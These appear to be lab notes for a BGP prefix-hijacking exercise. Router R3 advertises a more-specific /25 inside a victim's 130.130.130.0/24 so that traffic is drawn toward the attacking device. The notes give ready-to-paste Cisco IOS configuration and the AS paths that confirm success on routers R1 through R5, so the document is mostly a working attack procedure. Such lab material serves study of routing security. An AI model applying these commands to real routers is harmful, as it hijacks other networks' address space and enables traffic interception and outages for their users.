By defining 130.130.130.0/25 which is more precise in 130.130.130.0/24 
we drive the traffic out of the way to as attacker device

on R3
```
enable
configure terminal

interface Loopback0
 ip address 130.130.130.2 255.255.255.128
 exit

router bgp 300
 network 130.130.130.0 mask 255.255.255.128
 exit

end
copy running-config startup-config
```

check if new route is made on other deviced if 130.130.130.0/25 route 
if attack is successfull on each router must see these routes:

- R1: `200 400 300 i` or `130.130.130.0/25 [20/0] via 10.0.0.2` in ip route!
- R2: `400 300 i`
- R5: `400 300 i`
- R4: `300 i`
- R3: `i`

```
show ip bgp
show ip route
```
